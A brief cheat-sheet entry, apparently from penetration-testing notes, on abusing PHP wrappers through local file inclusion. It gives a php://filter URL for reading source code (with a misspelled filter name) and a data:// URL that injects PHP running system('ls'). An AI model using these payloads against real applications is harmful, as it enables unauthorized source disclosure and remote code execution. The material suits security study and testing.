# PHP Wrapper
PHP offers a large variety of wrapper to enhance the compatibility with other programming languages. If the Php application is not hardened or these features are activated on purpose, these can be abused by attackers to include files or read the source code of the application. Mixed with local file inclusion vulnerabilities this can a critical vulnerability.

## Read Source Code

```
http://<url>/index.php?page=php://filter/convert.base64encode/resource=index.php
```

## Execute Code

Attackers can even execute code by using php wrappers.

``` 
http://<URL>/index.php?page=data://text/plain,<?php%20echo%20system('ls');?>
```